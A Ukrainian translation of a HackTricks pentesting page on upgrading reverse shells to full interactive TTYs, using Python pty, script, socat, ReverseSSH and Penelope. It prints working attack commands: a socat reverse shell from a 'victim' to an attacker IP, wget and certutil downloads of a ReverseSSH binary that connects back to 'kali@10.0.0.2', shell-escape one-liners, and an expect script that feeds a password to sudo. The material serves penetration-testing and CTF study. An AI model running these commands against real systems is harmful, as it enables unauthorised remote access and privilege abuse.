# <span class="translation-source-anchor" id="full-ttys"></span>Повноцінні TTY

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="full-tty"></span>Повноцінний TTY

`/etc/shells` містить шляхи до допустимих оболонок входу й використовується деякими програмами; це не є універсальною вимогою для виділення PTY.<sup>[[3]](#references)[[4]](#references)</sup> Якщо програма, наприклад `pkexec`, відхиляє `SHELL` із повідомленням `The value for the SHELL variable was not found in the /etc/shells file`, переконайтеся, що точний шлях до оболонки (наприклад, `/bin/bash`) зазначений у `/etc/shells`.<sup>[[10]](#references)</sup> Послідовність відновлення `CTRL+Z`/`fg`, наведена нижче, використовує керування завданнями Bash; якщо поточна оболонка не Bash, запустіть Bash перед використанням цієї послідовності.<sup>[[7]](#references)</sup>

#### Python

`pty.spawn` у Python запускає програму, підключену до стандартних потоків вводу, виводу та помилок поточного процесу, завдяки чому Bash отримує псевдотермінал у цьому сеансі.<sup>[[4]](#references)</sup>

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

> [!TIP]
> Ви можете отримати **кількість** **рядків** і **стовпців**, виконавши **`stty -a`**; `-a` виводить усі поточні параметри термінала. Вивід команди залежить від термінала, тож використовуйте значення, отримані в поточному сеансі.<sup>[[11]](#references)</sup>

#### <span class="translation-source-anchor" id="script"></span>Скрипт

Утиліта `script` записує сеанс термінала; тут `/dev/null` відкидає файл запису сеансу, `-q` приховує повідомлення про початок і завершення, а `-c` запускає Bash замість оболонки за замовчуванням.<sup>[[5]](#references)</sup>

```bash
script /dev/null -qc /bin/bash #/dev/null is to not store anything
```

Після використання будь-якого з методів запуску PTY призупиніть сеанс Netcat і відновіть його з локальним режимом raw, а потім задайте середовище та розміри віддаленого термінала:

```bash
(inside the nc session) CTRL+Z;stty raw -echo; fg; ls; export SHELL=/bin/bash; export TERM=screen; stty rows 38 columns 116; reset;
```

#### socat

Слухач використовує поточний термінал у режимі raw із вимкненим локальним відлунням і приймає TCP-з’єднання на порту 4444. Команда на машині жертви виділяє pty, об’єднує stderr, створює сеанс, пересилає SIGINT і застосовує стандартні налаштування термінала; додайте `ctty`, якщо дочірньому процесу потрібен керівний термінал.<sup>[[6]](#references)</sup>

```bash
#Listener:
socat file:`tty`,raw,echo=0 tcp-listen:4444

#Victim:
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:10.0.3.4:4444
```

### <span class="translation-source-anchor" id="spawn-shells"></span>**Запуск оболонок**

- `python -c 'import pty; pty.spawn("/bin/sh")'`
- `echo os.system('/bin/bash')`
- `/bin/sh -i`
- `script -qc /bin/bash /dev/null`
- `perl -e 'exec "/bin/sh";'`
- perl: `exec "/bin/sh";`
- ruby: `exec "/bin/sh"`
- lua: `os.execute('/bin/sh')`
- IRB: `exec "/bin/sh"`
- vi: `:!bash`
- vi: `:set shell=/bin/bash:shell`
- nmap (старі версії з `--interactive`): `!sh`

Escape-послідовність Nmap залежить від версії: у пізніших випусках Nmap режим `--interactive` видалено, тож `!sh` працює лише у старих версіях.<sup>[[13]](#references)</sup>

## ReverseSSH

Зручний спосіб отримати **інтерактивний доступ до оболонки**, а також виконувати **передавання файлів** і **перенаправлення портів** — розмістити на цілі статично скомпонований SSH-сервер [ReverseSSH](https://github.com/Fahrj/reverse-ssh).<sup>[[1]](#references)</sup>

Нижче наведено приклад для `x86` зі стиснутим за допомогою UPX бінарним файлом, опублікованим у проєкті. Для інших архітектур або артефактів випуску скористайтеся [сторінкою випусків](https://github.com/Fahrj/reverse-ssh/releases/latest/) для навігації.<sup>[[1]](#references)</sup>

1. Підготуйте локальний хост для приймання вхідного SSH-з’єднання. У режимі прослуховування параметр `-l` вмикає прослуховувач, а `-p 4444` задає порт, на якому він приймає з’єднання від цілі.<sup>[[1]](#references)</sup>

```bash
# Drop it via your preferred way, e.g.
wget -q https://github.com/Fahrj/reverse-ssh/releases/latest/download/upx_reverse-sshx86 -O /dev/shm/reverse-ssh && chmod +x /dev/shm/reverse-ssh

/dev/shm/reverse-ssh -v -l -p 4444
```

- (2a) Цільова система Linux. Передайте той самий артефакт `upx_reverse-sshx86` до `/dev/shm/reverse-ssh` і зробіть його виконуваним. Параметр цілі `-p 4444` задає вказаний вище порт прослуховування, а `kali@10.0.0.2` вказує обліковий запис і хост для зворотного підключення.<sup>[[1]](#references)</sup>

```bash
/dev/shm/reverse-ssh -p 4444 kali@10.0.0.2
```

- (2b) Цільова система Windows. Для повноцінної інтерактивної PowerShell потрібна Windows 10 build 17763; див. [README проєкту](https://github.com/Fahrj/reverse-ssh#features).<sup>[[1]](#references)</sup>

```bash
# Drop it via your preferred way, e.g.
certutil.exe -f -urlcache https://github.com/Fahrj/reverse-ssh/releases/latest/download/upx_reverse-sshx86.exe reverse-ssh.exe

reverse-ssh.exe -p 4444 kali@10.0.0.2
```

У прикладі для Windows використовується `certutil` з параметрами `-f -urlcache`; Microsoft зазначає, що `-f` примусово виконує отримання URL-адреси, а доступні параметри залежать від версії, тому перевірте `certutil -?`, якщо цей формат недоступний.<sup>[[12]](#references)</sup>

- Після успішного встановлення зворотного з’єднання прослуховувач ReverseSSH у режимі зворотного підключення за замовчуванням прив’язується до порту `8888` (або до значення, переданого з `-b`), а вхідні з’єднання приймають будь-яке ім’я користувача з паролем за замовчуванням `letmeinbrudipls`. Віддалена оболонка працює з привілеями облікового запису, який запустив `reverse-ssh(.exe)`.<sup>[[1]](#references)</sup>

```bash
# Interactive shell access
ssh -p 8888 127.0.0.1

# Bidirectional file transfer
sftp -P 8888 127.0.0.1
```

## Penelope

[Penelope](https://github.com/brightio/penelope) автоматично підвищує привілеї Unix-подібних reverse shell до PTY, змінює розмір Unix-подібних терміналів і записує взаємодію з оболонкою; для оболонок Windows вона надає readline, але не підтримує зміну розміру термінала в реальному часі.<sup>[[2]](#references)</sup>

![Інтерфейс обробника reverse shell Penelope](https://github.com/user-attachments/assets/27ab4b3a-780c-4c07-a855-fd80a194c01e)

Запустіть `penelope`, щоб за замовчуванням слухати на `0.0.0.0:4444`; вхідні Unix-подібні оболонки після цього можна автоматично підвищити та записувати.<sup>[[2]](#references)</sup>

![Обробка та підвищення привілеїв вхідної оболонки за допомогою Penelope](https://github.com/user-attachments/assets/27ab4b3a-780c-4c07-a855-fd80a194c01e)

## <span class="translation-source-anchor" id="no-tty"></span>Без TTY

Якщо з якоїсь причини ви не можете отримати повноцінний TTY, ви **все одно можете взаємодіяти з програмами**, які очікують на введення користувача. У наведеному нижче прикладі Expect запускає `sudo`, очікує на запит пароля, надсилає пароль і повертає керування за допомогою `interact`; `sudo -S` читає пароль зі стандартного вводу. Використовуйте це лише в авторизованому лабораторному середовищі та не зберігайте справжні облікові дані в історії команд оболонки чи у файлах із вихідним кодом.<sup>[[8]](#references)[[9]](#references)</sup>

```bash
expect -c 'spawn sudo -S cat "/root/root.txt";expect "*password*";send "<THE_PASSWORD_OF_THE_USER>";send "\r\n";interact'
```

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [ReverseSSH — Статично скомпонований ssh-сервер із функцією зворотної оболонки для CTF та подібних завдань](https://github.com/Fahrj/reverse-ssh)
- [2] [Penelope — Обробник оболонок, який автоматизує кілька речей, щоб спростити життя](https://github.com/brightio/penelope)
- [3] [shells(5) — сторінка посібника Linux](https://man7.org/linux/man-pages/man5/shells.5.html)
- [4] [Python `pty` — документація Python](https://docs.python.org/3/library/pty.html)
- [5] [script(1) — сторінка посібника Linux](https://man7.org/linux/man-pages/man1/script.1.html)
- [6] [socat(1) — сторінка посібника Linux](https://man7.org/linux/man-pages/man1/socat.1.html)
- [7] [Довідковий посібник Bash — керування завданнями](https://www.gnu.org/s/bash/manual/bash.html)
- [8] [sudo(8) — сторінка посібника Linux](https://man7.org/linux/man-pages/man8/sudo.8.html)
- [9] [expect(1) — сторінка посібника Linux](https://man7.org/linux/man-pages/man1/expect.1.html)
- [10] [pkexec.c](https://github.com/polkit-org/polkit/blob/main/src/programs/pkexec.c)
- [11] [stty(1) — сторінка посібника Linux](https://man7.org/linux/man-pages/man1/stty.1.html)
- [12] [certutil](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [13] [Журнал змін Nmap](https://nmap.org/changelog.html)

{{#include ../../banners/hacktricks-training.md}}
